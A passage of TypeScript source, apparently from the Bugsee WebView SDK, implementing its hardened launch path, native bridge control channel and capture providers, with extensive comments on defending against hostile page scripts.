    // `"bridge"`: the native sink is attached; `"port"`: it is absent and a doorbell port was adopted; `"none"`: neither (#840).
    sink: (): string => {
      try {
        return slot.session.sink() === 'bridge' ? 'bridge' : slot.late.adopted ? 'port' : 'none';
        /* v8 ignore start -- defensive: `bridge.available` is a guarded read; this answer is pulled by native through evaluateJavascript */
      } catch {
        return 'none';
      }
      /* v8 ignore stop */
    },
    drain: (secret?: string, maxChars?: number): string | null => drainSlot(slot, secret, maxChars),
  });
  let failed = false;
  let failure: unknown;
  try {
    ObjectDefineProperty(global, '__bugsee_bridge', {
      value: api,
      writable: false,
      configurable: false,
      enumerable: true,
    });
    slot.installed = true;
  } catch (error) {
    // Something already owns the name on a non-configurable binding — a hostile page that ran first, or a
    // host that pre-defined it. Nothing can be reclaimed here, so let the session run WITHOUT a control entry
    // rather than throwing out of launch(). `installed` stays false, and the caller uses it to fail CLOSED (see
    // the `obscuring` capability). It is not reported from here: the host's `onError` can reach page code, and a
    // `launch()` from there must find the caller's hold already taken (#878).
    failed = true;
    failure = error;
  }
  // Cached either way, so a repeat launch does not retry a defineProperty that is guaranteed to throw and
  // re-report the same failure once per launch.
  weakSet(BRIDGE_SLOTS, global, slot);
  return { slot, failed, failure };
}

const withUrl = (url: UrlProducerDeps | undefined): { url?: UrlProducerDeps } =>
  url !== undefined ? { url } : {};

/** The launched WebView client — the public SDK surface. */
export type Bugsee = BugseeClient;

/** Bound on stop()'s repeated release of held reports (each round can hand on the reports a handler logged in the round before). */
const MAX_RELEASE_ROUNDS = 5;

const PAGE_STRIPPED_SEAMS: readonly string[] = [
  'global',
  'carrier',
  'window',
  'document',
  'clock',
  'scheduler',
  'captureStore',
  'systemMetricsSampler',
];

/** {@link PAGE_STRIPPED_SEAMS} as a null-prototype lookup table: no prototype to walk, no method a page could replace. */
const STRIPPED_SEAM_TABLE: Record<string, true> = ObjectCreate(null) as Record<string, true>;
for (let i = 0; i < PAGE_STRIPPED_SEAMS.length; i += 1) {
  STRIPPED_SEAM_TABLE[PAGE_STRIPPED_SEAMS[i] as string] = true;
}

/**
 * Launch the Bugsee WebView SDK. A per-WebView singleton (a repeat call is ignored). Returns the started client.
 *
 * This is the PAGE-REACHABLE entry (`BugseeWebView.launch`), so the injectable seams (`global`, `carrier`,
 * `window`, `document`, `clock`, `scheduler`, `captureStore`, `systemMetricsSampler`) are dropped here: page script
 * could otherwise pass a fresh `{ global: {}, carrier: {} }` and look like a first launch, minting a second LIVE
 * client. Tests and embedders that need the seams call {@link launchWithSeams}.
 */
export function launch(appToken: string, options: BugseeWebViewLaunchOptions = {}): Bugsee {
  const given = (typeof options === 'object' && options !== null ? options : {}) as Record<
    string,
    unknown
  >;
  // A null-prototype bag: nothing planted on `Object.prototype` (a data property OR an accessor, and the
  // non-seam options `controlNonce` / `lifecycleEventsListener` too) can be inherited into the launch.
  const safe: Record<string, unknown> = ObjectCreate(null) as Record<string, unknown>;
  // Guarded (round 20): a list that cannot be taken (a revoked Proxy) is no options, and an option that cannot be read is left out.
  try {
    // A counted loop over the list and a lookup in a null-prototype table: `for...of` reads the page-owned array iterator (a patched `next` can yield a key
    // `given` does not own, whose read then walks `Object.prototype` with `this` = `given`, which holds the nonces) and `Array.prototype.includes` can be patched
    // to let a seam (or a nonce) through or be stripped (#859).
    const names = ObjectKeys(given);
    for (let i = 0; i < names.length; i += 1) {
      const key = names[i] as string;
      if (STRIPPED_SEAM_TABLE[key] === true) continue;
      try {
        safe[key] = given[key];
      } catch {
        // unreadable: left out
      }
    }
  } catch {
    // unlistable: no options
  }
  return launchWithSeams(appToken, safe as BugseeWebViewLaunchOptions);
}

/** Names the producers that run alongside a caller sampler (`sensors: false`) own: battery x4, route, view, and url when built. */
function producerOwnedNames(withUrl: boolean): ReadonlySet<string> {
  return new Set<string>([
    TraceName.BATTERY,
    TraceName.CHARGING,
    TraceName.BATTERY_CHARGING_TIME_S,
    TraceName.BATTERY_DISCHARGING_TIME_S,
    TraceName.ROUTE,
    TraceName.VIEW,
    ...(withUrl ? [TraceName.URL] : []),
  ]);
}

/** What a launch tells its wrapper, so a throw can be undone: the slot it published into and the session it installed (if it got that far). */
interface LaunchProgress {
  slot?: BridgeSlot;
  mine?: BridgeSession;
  /** This launch set `slot.launching`, so it is the one that clears it. */
  holds?: true;
}

/** {@link launch} with the injectable seams honoured. NOT for page-reachable surfaces (see {@link launch}). */
export function launchWithSeams(
  appToken: string,
  rawOptions: BugseeWebViewLaunchOptions = {},
): Bugsee {
  // Null-prototype: `progress.slot = bridgeSlot` writes a member that is not there yet, which on an ordinary object lands in a setter planted on
  // `Object.prototype` and hands the page the slot (the ring and the drain secret) (#859).
  const progress = ObjectCreate(null) as LaunchProgress;
  try {
    return launchCore(appToken, rawOptions, progress);
  } catch (error) {
    // A launch that dies after the binding was published must not leave a bridge saying "nothing to mask": whatever session it had installed (or the
    // stopped one it found) goes back to NOT_LAUNCHED, whose snapshot is `null` (native masks the whole view). Only the session THIS launch installed, or
    // the stopped one, is taken back: a LIVE session that was already there (a repeat launch that threw on its way out) is left alone.
    const slot = progress.slot;
    if (slot !== undefined) {
      slot.launchFailed = true;
      slot.told.reset();
      if (slot.session === progress.mine || slot.session === INERT_SESSION) {
        slot.session = NOT_LAUNCHED;
      }
    }
    throw error;
  } finally {
    if (progress.holds === true) {
      (progress.slot as BridgeSlot).launching = false;
    }
  }
}

function launchCore(
  appToken: string,
  rawOptions: BugseeWebViewLaunchOptions,
  progress: LaunchProgress,
): Bugsee {
  // Idempotent. The IIFE entry already did this at evaluation; this is for every other way in (the npm entry, a test).
  getShadowTracker();
  // The application's onError, made safe ONCE: every part of the SDK it is handed to then calls a sink whose throw or rejection is
  // contained and never re-entered (see unnested-sink.ts), never a raw one.
  const options = withGuardedOnError(rawOptions, unnestedSink);
  const sdkVersion = options.sdkVersion ?? SDK_VERSION;
  const carrier = options.carrier;
  const global = (options.global ?? PinnedGlobalThis) as { __bugsee_bridge?: unknown };

  const binding = bridgeSlotFor(global);
  const bridgeSlot = binding.slot;
  progress.slot = bridgeSlot;

  // Held from BEFORE the first read of the page-writable carrier until this launch has published its client or thrown. Nothing says
  // "launched" before that, so a `launch()` from page code run in between would be a second whole launch inside this one, with options of
  // its own: it would take over the session and the mask pull (#878).
  const reentrant = bridgeSlot.launching;
  if (!reentrant) {
    bridgeSlot.launching = true;
    progress.holds = true;
  }
  // `onError` is contained: it belongs to the host app and must not take launch() down.
  if (binding.failed) {
    neverThrow(() => options.onError?.(binding.failure), undefined);
  }
  // Recorded before anything here can throw, so that the launch after one that did cannot mask less. Anything but `false` or absent asks.
  if (options.maskSilentFrames !== undefined && options.maskSilentFrames !== false) {
    bridgeSlot.maskSilent = true;
  }

  // The lifecycle listener must not live on the page-reachable carrier: move it module-private BEFORE
  // anything installs one (the `lifecycleEventsListener` option is installed during client creation below).
  sealCarrierLifecycleSlot(carrier);

  // The carrier holds the FACADE, so its presence is the "already launched" signal; the client to hand
  // back comes from module scope — RESTRICTED, because `launch` is a page global and a repeat call is
  // therefore a page-reachable request for the live client. See `restrictedClientFor`.
  // `launchedClients` is module-private, so it stays set when page script clears the page-writable `carrier.client`.
  // Looked up by the carrier AND by the control global: `carrier` is a page-suppliable option (a fresh `{}` would
  // otherwise look like a first launch), but the page cannot make the native bridge global a different object.
  const launchedClient =
    weakGet(launchedClients, carrierKey(carrier)) ?? weakGet(launchedClients, global as object);
  if (
    reentrant ||
    getCarrierClient<unknown>(carrier) !== undefined ||
    launchedClient !== undefined
  ) {
    // Told once per session through each handler, however many repeats there are: a handler that launches again (after an `await`, out of
    // reach of the sink's own guard) on every error would otherwise never end. `stop()` and a launch that throws end the session (#878).
    // A second copy of the module hears of no stop() of a session it did not launch: another client on the carrier is a new one.
    if (launchedClient === undefined && !reentrant) {
      const current = getCarrierClient<unknown>(carrier);
      if (current !== bridgeSlot.toldFor) {
        bridgeSlot.toldFor = current;
        bridgeSlot.told.reset();
      }
    }
    const tell = bridgeSlot.told.tell(rawOptions.onError);
    if (tell) {
      options.onError?.(
        new Error(
          'Bugsee.launch() called more than once in this WebView; the repeat call is ignored',
        ),
      );
    }
    // A second evaluation of the bundle (WebKit re-runs a document-start script after `document.open()`) lands here: the running copy's
    // window/document listeners may be gone, so it is told to re-attach them. Nothing else of a repeat launch changes.
    neverThrow(
      () =>
        findRunningGuard(options.window ?? hostGlobal<object>('window', options.onError))?.rearm(),
      options.onError,
    );
    // Never `undefined as Bugsee`: a second module copy that did not perform the launch would hand back
    // a value whose first method call is a TypeError. An inert client is diagnosable; a crash is not.
    return launchedClient !== undefined
      ? restrictedClientFor(launchedClient, options.onError)
      : inertClient(options.onError, carrier, tell && !reentrant);
  }

  // An accepted launch is a new session: every handler is told of its ignored launches again. `stop()` does this too, but a second module
  // copy that takes over heard of none.
  bridgeSlot.told.reset();

  // A page's repeat launch() returned above, so it never redirects the tracker's reports.
  // Every accepted launch names the sink (none clears the previous client's); stop() releases it.
  const shadowSink = options.onError;
  setShadowErrorSink(shadowSink);
  const resolved = resolveLaunchOptions(
    options as unknown as Record<string, unknown>,
    WEBVIEW_OPTION_DEFINITIONS,
    options.onError,
  );
  // Masking is not switchable. The retired `captureObscuring` option is accepted for compatibility, ignored, and reported once.
  if (options.captureObscuring !== undefined) {
    options.onError?.(
      new Error(
        'captureObscuring is deprecated and ignored: masking of sensitive fields cannot be switched off',
      ),
    );
  }

  const services = createServiceContainer();

  // The JS→native channel + the streaming capture store: every captured entry is posted across the boundary
  // immediately (native is the ring + bundler). No transport / upload pipeline / bundle store / IndexedDB.
  bridgeSlot.report = options.onError;
  bridgeSlot.reported = { stale: false, oversize: false, rejected: false };
  if (options.clock !== undefined) {
    const seam = options.clock;
    bridgeSlot.clock = createGuardedClock(() => seam.wallNow()); // tests only: the page-reachable launch strips the `clock` seam
  }
  // The first non-empty controlNonce of this global is the drain secret for good: a page that calls `launch` again after `stop()` with a nonce
  // of its own must not be able to replace it (native keeps one nonce per WebView across stop/launch).
  if (
    bridgeSlot.drainSecret === undefined &&
    typeof options.controlNonce === 'string' &&
    options.controlNonce !== ''
  ) {
    bridgeSlot.drainSecret = options.controlNonce;
  }
  const bridge = createHostBridge({
    global,
    ring: bridgeSlot.ring,
    now: bridgeSlot.clock, // ONE clock for stamping and for aging: two guarded clocks would freeze at different times under a broken Date.now
    onHeld: () => ringDoorbell(bridgeSlot.late),
    // Stamped on every outgoing message so native can distinguish this SDK's capture from a page script's
    // A SEPARATE secret from `controlNonce`, deliberately: this one necessarily travels the wire,
    // so a script that shadowed `BugseeBridge` before we pinned it (the page-ready fallback) reads it. That
    // costs forged capture, which such a script could already produce. Reusing the control nonce here would
    // additionally hand it `cmd:"stop"` — turning a tap into a kill switch.
    ...(options.captureNonce !== undefined ? { nonce: options.captureNonce } : {}),
    ...(options.transport !== undefined ? { transport: options.transport } : {}),
    ...(options.onError !== undefined ? { onError: options.onError } : {}),
  });
  // One per-session monotonic sequence shared by the capture stream + the report path (so seq is global).
  let seqN = 0;
  const seq = (): number => seqN++;
  // Control state flipped by native commands: `paused` drops the capture stream while backgrounded; flush
  // + stop delegate to `publicClient`, assigned at the end of launch — the onCommand closure reads it only when
  // native actually sends a command (always after launch returns). `snapshot` re-pushes the current secure-area
  // rects via the obscuring channel (assigned below; native usually PULLS them synchronously via
  // `__bugsee_bridge.snapshot()`, but the command path lets it request an async refresh).
  let paused = false;
  // Declared before the capture store and the report pipeline (and before the sub-frame return below), which read them.
  let releasing = false; // stop() is handing the held reports on (its release runs the application's handlers)
  let byePosted = false; // `bye` finalized this stream: a report that arrives later (held, or logged by a handler) is dropped, not posted behind it
  let publicClient: Bugsee;
  let obscuring: ObscuringChannel | undefined; // TOP frame: the native I/O channel
  // Set once the probe has run (below). Read by BOTH the start() path and the native snapshot command.
  let obscuringWorks = false;
  // The per-session control token. Minted from a CSPRNG — NOT `randomId()`, whose
  // fallback is `Math.random()` and which documents itself as unsuitable for secrets (see control-token.ts).
  // `undefined` when the runtime has no CSPRNG: the channel then stays unauthenticated, which is the
  // documented pre-upgrade state and strictly better than a token the page can predict.
  //
  // Read `bridge.available` HERE, before anything is posted, and use the one answer for both the published
  // hello and the enforcing side. Deciding twice would risk the two disagreeing — enforcing a token the
  // handshake never published locks native out permanently.
  // `mintControlToken()` reads `globalThis`, NOT the injected `global`: that option is a seam for the
  // bridge SURFACE (`BugseeBridge` / `__bugsee_bridge`), not a realm, and the CSPRNG must come from the
  // realm actually executing this code.
  //
  // A NATIVE-minted nonce supersedes all of that when present. Native interpolates it into the
  // bundle it injects, so it reaches this SDK by a route the page never observes, and native knew it before
  // the first message — no publication in `hello`, no open period, no latch to arm. The JS-minted token
  // remains for hosts that pass no nonce.
  const nativeSecret = options.controlNonce;
  const controlToken =
    nativeSecret === undefined && bridge.available ? mintControlToken() : undefined;
  // Set once native has answered the handshake (the control reply): until then it cannot have declared anything,
  // so "native has not declared blackout support" is not yet a finding. `judgeNativeBlackout` is bound
  // below, where the blackout state exists.
  let nativeReplied = false;
  let judgeNativeBlackout: (() => void) | undefined;
  // The trace names the NATIVE host writes (battery, orientation, app state, connection, fps, view, display, capture, ...): a
  // LIVE set the traces provider consults for every value. It starts as the built-in WebView table (fail closed: nothing
  // the host owns leaks before native answers the handshake) and native's `config.hostOwnedTraces` REPLACES it.
  const hostOwned =
    typeof __BUGSEE_INJECTED_WEBVIEW__ !== 'boolean'
      ? createTraceSuppression({ host: WEBVIEW_HOST_OWNED_TRACES })
      : undefined;
  // Says once what a launch or a reply asks of the injected script that it does not have (bound below).
  let askedAbsent: ((capture: unknown) => void) | undefined;
  // Runtime capture switches native drives over `control.config.capture` (ANDed with the launch options). Masking has no entry.
  const switches = createCaptureSwitches(options.onError);
  // Writes the resource rows still waiting for `load` and idle time (bound below, with the network capture): whenever the stream
  // is about to stop taking them, or a report is about to cross.
  let flushQueuedRows = (): void => {};
  const control = createBridgeControl({
    onCapture: (capture) => {
      switches.apply(capture);
      askedAbsent?.(capture);
    },
    onHostOwned: (names) => hostOwned?.setLayer('host', names),
    onApplied: () => {
      nativeReplied = true;
      judgeNativeBlackout?.();
    },
    token: controlToken,
    ...(nativeSecret !== undefined ? { nativeSecret } : {}),
    // The latch lives on the per-global slot, not in this closure, so a page-forced relaunch inherits it.
    auth: bridgeSlot.auth,
    onError: options.onError,
    reportTrigger: options.reportTrigger ?? false,
    onCommand: (command) => {
      if (command === 'pause') {
        flushQueuedRows();
        paused = true;
      } else if (command === 'resume') {
        if (paused) flushQueuedRows(); // what arrived while paused is dropped, as it was when rows were written on arrival
        paused = false;
      } else if (command === 'flush') {
        flushQueuedRows();
        // for a host that wants the timeline current (before a frame, a report): writes the rows waiting for `load` and awaits
        // the client's pending work. No host sends it today; one that sent it often during loading would undo their deferral.
        void publicClient.flush();
      } else if (command === 'stop') {
        void publicClient.stop();
      } else if (command === 'snapshot' && obscuringWorks) {
        // Gated on the same probe as `start()`. Ungated, native asking for a frame got a `secure` message
        // it had never negotiated — on the page whose collection was just declared broken. "Silent on the
        // wire" has to cover every path that reaches the wire, not the one the fix was looking at.
        obscuring?.emit();
      }
      // unknown → ignored.
    },
  });
  // redaction provenance: read the live `filters` service (registered by createClient into `services` below,
  // mutated by the JS-side filter options + the returned client's set* methods) to stamp each crossing's `red`
  // flag — per entry type for the stream, per report handler for incidents. Lazy: the store/pipeline are built
  // before the service is registered, and a filter may be set after launch.
  const provenance = createRedactionProvenance((): FilterStore | null =>
    services.getProvider(FiltersToken).getImmediate({ optional: true }),
  );
  const captureStore =
    options.captureStore ??
    createHostBridgeCaptureStore({
      bridge,
      seq,
      // After `bye` nothing crosses: not a report, and not a capture entry an application handler writes while stop() releases.
      paused: () => paused || byePosted,
      redactedFor: provenance.forEntry,
    });
  // The report path replaces bundle-assembly+upload: every detected incident / logException streams up as
  // a `crash` entry (always), plus a report TRIGGER gated on `reportTrigger` (read dynamically).
  const reportPipeline = createWebViewReportPipeline({
    bridge,
    reportTriggerEnabled: () => control.config.reportTrigger,
    seq,
    redacted: provenance.forReport,
  });
  let handedOn = 0; // reports the pipeline has taken: stop() repeats its release while that still grows
  let toldDropped = false;
  const triggerPipeline: typeof reportPipeline = {
    report: (request) => {
      if (byePosted) {
        // Backstop: stop() releases until nothing more is handed on, so this is a report logged after the stream ended. Told once.
        if (!toldDropped) {
          toldDropped = true;
          neverThrow(
            () =>
              options.onError?.(
                new Error(
                  'Bugsee: a report arrived after the WebView stream ended (bye) and was dropped',
                ),
              ),
            undefined,
          );
        }
        return Promise.resolve({ ok: false });
      }
      handedOn += 1;
      flushQueuedRows();
      return reportPipeline.report(request);
    },
  };

  const client = createClient({
    // Process-level state (the lifecycle listener, the blackout flag) lives on the carrier, so the listener is
    // the same one every client of this WebView sees.
    carrier: carrier ?? PinnedGlobalThis,
    // stop() clears the carrier slot and makes the control binding inert, so a stopped client must not be
    // restarted in place: a new one comes from `launch(appToken)`.
    restartable: false,
    detectedReportLimit: options.limitDetectedReports,
    // The browser's multi-engine parser: core's default is V8-only, so a Safari/Firefox stack (every iOS
    // WebView) would ship `frames: []` in crash.json.
    stackParser: parseStack,
    // A failed dynamic import has no stack frames in any browser engine: the shared enricher names the module instead of
    // shipping `frames: []` (the detection providers imported above already use it; this is the logException path).
    enrichFrames: createBrowserFrameEnricher(),
    // A logged report waits one task before it crosses (#336): the application's `catch (e) { logException(e); throw e }` is ONE report,
    // an unhandled error, on WebKit too (it fires the window `error` event after the queued microtasks). flush() / stop() end the wait.
    holdLoggedReport: nextTask,
    ...(options.lifecycleEventsListener !== undefined
      ? { lifecycleEventsListener: options.lifecycleEventsListener }
      : {}),
    // Breadcrumbs are read per call (`client.addBreadcrumb`), so the runtime value reaches them through the gate; the other
    // sources are providers, which `gate*Provider` stops and restarts.
    isEnabled: (option) =>
      resolved.isEnabled(option) &&
      (option !== BugseeOption.CaptureBreadcrumbs || switches.allows('captureBreadcrumbs')),
    launchOptions: resolved.options,
    launchOptionsView: { effective: resolved.canonical, host: resolved.host },
    services,
    captureStore,
    triggerPipeline,
    appToken,
    ...(options.clock !== undefined ? { clock: options.clock } : {}),
    ...(options.scheduler !== undefined ? { scheduler: options.scheduler } : {}),
    ...(options.onError !== undefined ? { onError: options.onError } : {}),
  });

  // Install any JS-side redaction filters into the `filters` service via the facade. The capture providers
  // + the report path then run them before crossing; the provenance above stamps `red` accordingly.
  if (options.networkFilter !== undefined) {
    client.setNetworkEventFilter(options.networkFilter);
  }
  if (options.logFilter !== undefined) {
    client.setLogEventFilter(options.logFilter);
  }
  if (options.breadcrumbFilter !== undefined) {
    client.setBreadcrumbFilter(options.breadcrumbFilter);
  }
  if (options.reportHandler !== undefined) {
    client.setReportHandler(options.reportHandler);
  }

  // Service manifests on the carrier are NOT read here (#878): the host is native and its script launches before any page code, so whatever a
  // late copy would find there is the page's. They are how an application registers services on the other platforms.

  // Capture providers: console→log; network umbrella (fetch/xhr/ws/sse); system traces (performance.memory);
  // system events (process_started + pagehide); user input (clicks/keys → the SDK-captured `input` stream,
  // never events.user — that stream is reserved for application-supplied client.event() data) plus the
  // state-change half of that split (change/submit/focus → `ui.*` breadcrumbs). Each carrier-shared
  // interceptor self-skips when its controllingOption is off. (The DOM viewtree + obscuring + error/crash +
  // performance streams land in later slices.)
  const win = options.window ?? hostGlobal<WindowEvents>('window', options.onError);
  // Reading a host global can throw (blocked frame, hostile proxy): that must not fail launch.
  // `options.document`, else the INJECTED window's document, else (no window at all) the host document.
  const domDocument =
    options.document ??
    (win !== undefined
      ? hostRead(() => (win as unknown as { document?: Document }).document, options.onError)
      : hostGlobal<Document>('document', options.onError));

  // The SDK's own `window`/`document` listeners are recorded from here until launch returns, and re-attached when the page rewrites its
  // document (`document.open()` erases them all, see listener-guard.ts).
  const guard = createListenerGuard(
    win as Parameters<typeof createListenerGuard>[0],
    domDocument as unknown as Parameters<typeof createListenerGuard>[1],
    options.onError,
  );
  guard.begin();

  // === SUB-FRAME: obscuring only, and nothing else =============================================
  //
  // A WebView has ONE Bugsee session, owned by the top frame. A sub-frame that is injected exists to
  // contribute its secure-area rects to the top frame's composed union — that is the whole job.
  //
  // Everything below this branch is deliberately skipped in a sub-frame:
  //  - `hello`: the protocol is one handshake per WebView. N frames posting N hellos makes the session id,
  //    N sessions' worth of handshakes for one WebView. (The sharper version — whichever frame's hello decided
  //    the retained token and the obscuring capability — is gone: native retains nothing, and `caps`
  //    decides nothing.)
  //  - the control token: a sub-frame can never RECEIVE control — `evaluateJavascript` targets the top
  //    frame — so a token minted here is unusable, and if native retained it the TOP frame's own control
  //    would be rejected as a mismatch.
  //  - capture: each frame keeps its own `seq` from 0, so entries from different frames collide in
  //    ordering. And the design keeps Bugsee OUT of third-party content — running
  //    a full capture stack inside every ad/OAuth/payment iframe is the opposite of that.
  //  - `client.launch()`: `isLaunched()` stays false, which is truthful. This frame captures nothing.
  //
  // The client is still constructed and returned so the public signature holds and the host's `stop()`
  // works; it simply never starts.
  const w = win as { top?: unknown } | undefined;
  const isTopFrame = frameIsTop(w, options.onError);
  // `win !== undefined` is not a redundant guard: it is what tells the type system that a sub-frame always
  // HAS a window. `isTopFrame` is derived from `win`, so `!isTopFrame` already implies it is defined —
  // spelling it here keeps the composer's `window` unconditional instead of leaving an unreachable branch.
  if (win !== undefined && !isTopFrame) {
    // The composer is built only when there is a DOM; both shapes release the shadow tracker's error sink on stop (#740): a stopped
    // sub-frame client must stop receiving the tracker's reports, as the top frame's stop does.
    let childComposer: ReturnType<typeof createObscuringComposer> | undefined;
    if (domDocument !== undefined) {
      childComposer = createObscuringComposer({
        document: domDocument as unknown as ComposerDocument,
        window: win as unknown as ComposerWindow,
        ...(options.onError !== undefined ? { onError: options.onError } : {}),
        isTopFrame: false,
        // masking fails closed: anything but an explicit `false` (or absent) turns the silent-frame mask on (#879)
        ...(bridgeSlot.maskSilent ? { maskSilentFrames: true } : {}),
      });
      // The composer is called directly here, so its failures would escape launch() — and `window.parent`
      // is [Replaceable], so one line of page script is enough to make it throw.
      const started = childComposer;
      neverThrow(() => started.start(), options.onError);
    }
    publicClient = {
      ...client,
      stop(timeout?: number): Promise<boolean> {
        const stopping = childComposer;
        if (stopping !== undefined) {
          neverThrow(() => stopping.stop(), options.onError);
        }
        clearShadowErrorSink(shadowSink);
        guard.dispose();
        retireGuard(guard);
        bridgeSlot.told.reset();
        if (bridgeSlot.report === options.onError) {
          bridgeSlot.report = undefined; // as the top frame's stop: a stopped launch hears no more of what a page-driven pull reports
        }
        return client.stop(timeout);
      },
    };
    weakSet(launchedClients, carrierKey(carrier), publicClient);
    weakSet(launchedClients, global as object, publicClient);
    setCarrierClient(carrierFacadeFor(publicClient), carrier);
    guard.end();
    publishGuard(win, guard);
    // A sub-frame launch FINISHED: it has no native rects to give (its masks bubble to the parent), so a pull answers `'[]'`, as before; only a launch that
    // never finished is `null`.
    bridgeSlot.session = INERT_SESSION;
    return publicClient;
  }

  const consoleInterceptor = getOrCreateInterceptor(
    'console',
    // A WebView IS a real browser engine — WKWebView is JavaScriptCore, Android WebView is V8 — so this
    // tier spans both stack dialects and needs the dispatching parser. Core's V8-only default yields
    // zero frames for JavaScriptCore's `fn@loc` stacks, silently dropping `console.trace()`'s stack on
    // every iOS WebView.
    () => createConsoleInterceptor({ stackParser: parseStack }),
    carrier,
  );
  client.addCaptureProvider(
    gateCaptureProvider(
      createLogCaptureProvider(consoleInterceptor),
      switches,
      'captureLogs',
      options.onError,
    ),
  );
  const captureBodies = resolved.options.get(BugseeOption.CaptureNetworkBodies, true);
  const maxBodyBytes = resolved.options.get(BugseeOption.CaptureNetworkBodySizeLimit, 20480);
  // A capture leaf, on by default: like every capture switch an INVALID value (not a boolean) fails closed (OFF) and is reported.
  const webSocketOn = resolveFailClosedBoolean(options.captureWebSocket, true);
  if (!webSocketOn && options.captureWebSocket !== false) {
    reportGuarded(
      options.onError,
      new Error(
        `captureWebSocket must be a boolean (got ${typeof options.captureWebSocket}); using false`,
      ),
    );
  }
  const network = installNetworkCapture({
    carrier,
    captureBodies,
    maxBodyBytes,
    ...(webSocketOn ? {} : { captureWebSocket: false }),
    // Sub-resource rows (#831): their own provider, same gate. `urlKey` is for the BRIDGE only (native de-duplicates on it, never stores it).
    ...resolveResourceTimingInstall({
      value: options.captureResourceTiming,
      defaultOn: RESOURCE_TIMING_DEFAULT,
      durationSec: resolved.options.get(BugseeOption.Duration, 60),
      urlKey: true,
      group: bridge.group, // the rows written together cross as one `batch` (#915)
      // The page's load waits for no resource row (#1044): they are written after it, a few per task, in idle time.
      ...(typeof win?.addEventListener === 'function' &&
      typeof (win as { setTimeout?: unknown }).setTimeout === 'function'
        ? {
            defer: deferredWrites(
              createAfterLoadScheduler(
                win as unknown as AfterLoadWindow,
                domDocument as unknown as { readyState?: string } | undefined,
              ),
              (error) => reportGuarded(options.onError, error),
            ),
          }
        : {}),
      report: (error) => reportGuarded(options.onError, error),
    }),
  });
  if (network.resourceTiming !== undefined) {
    const { source } = network.resourceTiming;
    flushQueuedRows = () => neverThrow(() => source.flushHeld(), options.onError);
    // Bound before the providers' own gates, so what waits is written while they still take it.
    switches.bind('captureNetwork', (on) => {
      if (!on) flushQueuedRows();
    });
  }
  client.addCaptureProvider(
    gateCaptureProvider(network.provider, switches, 'captureNetwork', options.onError),
  );
  if (network.resourceTiming !== undefined) {
    client.addCaptureProvider(
      gateCaptureProvider(
        network.resourceTiming.provider,
        switches,
        'captureNetwork',
        options.onError,
      ),
    );
  }
  // The WebSocket leaf is switched by stopping that one leaf (its constructor is restored at once, unless a page library has subclassed it since: then ours stays underneath, inert); with the launch value off there
  // is no leaf, so the control value cannot turn it on.
  switches.bind('captureWebSocket', (on) => network.setWebSocketEnabled(on));
  if (typeof __BUGSEE_INJECTED_WEBVIEW__ !== 'boolean') {
    // HTTP server errors (5xx) → `error` reports (mechanism http-error). Off unless `detectHttpErrors`.
    client.addDetectionProvider(createHttpErrorDetectionProvider(network.interceptor));
    // ONE lifecycle tracker over the host page's window+document, shared by the traces and the events source.
    const lifecycle = applicationTrackerFor(
      {
        ...(win !== undefined ? { window: win } : {}),
        ...(domDocument !== undefined ? { document: domDocument } : {}),
      },
      options.onError,
    );
    const captureUrl = resolved.options.get<boolean>(CAPTURE_URL_OPTION_KEY, true);
    // Undefined when URL capture is off or the window cannot be read: then no url producer is built and the sampler may write `url`.
    const urlDeps = captureUrl
      ? urlProducerDepsFor(win, {
          ...(carrier !== undefined ? { carrier } : {}),
          urlSanitizer: options.urlSanitizer,
          ...(options.onError !== undefined ? { onError: options.onError } : {}),
        })
      : undefined;
    client.addCaptureProvider(
      gateCaptureProvider(
        createSystemTracesProvider({
          // A `systemMetricsSampler` REPLACES the sensor traces (heap, connection, orientation, app_state, fps), as on Node; battery,
          // route, view and url (when captured) still run and OWN their names: a sampler row under them is dropped (one writer per
          // name, #158), even when native hands a host-owned name back.
          ...(options.systemMetricsSampler !== undefined
            ? {
                sample: withoutTraceNames(
                  options.systemMetricsSampler,
                  producerOwnedNames(urlDeps !== undefined),
                ),
              }
            : {}),
          suppression: hostOwned as NonNullable<typeof hostOwned>,
          producers: createBrowserSystemTraceProducers(
            {
              // Every surface comes from the INJECTED window/document; the host globals only without a window.
              ...(win !== undefined
                ? browserTraceEnvFrom(win, domDocument, options.onError)
                : {
                    ...defaultBrowserTraceEnv(options.onError),
                    ...(domDocument !== undefined ? { document: domDocument } : {}),
                  }),
              ...(options.systemMetricsSampler !== undefined ? { sensors: false } : {}),
              captureUserIdle: resolved.options.get<boolean>(CAPTURE_USER_IDLE_OPTION_KEY, false),
              ...withUrl(urlDeps),
              // `route` / `view`: the page's own router state (`client.setRoute` / `setView`, fed by the framework adapters)
              routeViewState: screenTrackerFor(carrier, options.onError),
              lifecycle,
              ...(options.scheduler !== undefined ? { scheduler: options.scheduler } : {}),
            },
            options.onError,
          ),
          refreshMs: deriveRefreshMs(resolved.options.get(BugseeOption.Duration, 60) * 1000),
          ...(options.onError !== undefined ? { onError: options.onError } : {}),
          ...(options.scheduler !== undefined ? { scheduler: options.scheduler } : {}),
        }),
        switches,
        'captureSystemTraces',
        options.onError,
      ),
    );
    if (win !== undefined) {
      const matchMedia = boundMatchMedia(win, options.onError);
      client.addCaptureProvider(
        createSystemEventsProvider(
          // DROP mode: this source announces `process_started` each time it activates, so a switch-off must not release it.
          gateSource(
            createBrowserSystemEventsSource({
              window: win,
              ...(domDocument !== undefined ? { document: domDocument } : {}),
              lifecycle,
              detectPrivateMode: false, // explicit: never inherit ON from an earlier launch on the same window
              ...(options.scheduler !== undefined ? { scheduler: options.scheduler } : {}),
              ...(matchMedia !== undefined ? { matchMedia } : {}),
              ...(options.onError !== undefined ? { onError: options.onError } : {}),
            }),
            switches,
            'captureSystemEvents',
            'drop',
          ),
        ),
      );
    }
  } else {
    askedAbsent = reportAbsentFeatures(options, (error) => reportGuarded(options.onError, error));
  }
  // Input capture: one carrier-shared DOM source (capture-phase, passive, observe-only) → the dedicated
  // `input` stream. NOT `events.user`: that stream carries the embedded app's own `client.event()` data,
  // and SDK code must never write into a `user.*` stream.
  // The client's blackout gate gates every interaction source below (same as the browser tier): a blacked-out
  // embedded page streams no presses, wheel turns or ui.* breadcrumbs to the host.
  const blackout = client.getService(BlackoutToken);
  // Tell the NATIVE host. This SDK stops its own capture, but a WebView's pixels are recorded by the host
  // (video / screenshots), which only it can pause. A message it does not understand is ignored by an older
  // receiver, so the host has to DECLARE support (`config.blackout`); until it has, or when there is no
  // bridge to deliver to at all, say so once: the integrator must know the native video keeps running.
  let warnedNativeBlackout = false;
  // Only the client that owns the process may speak for it: one that has been stopped (its stream is
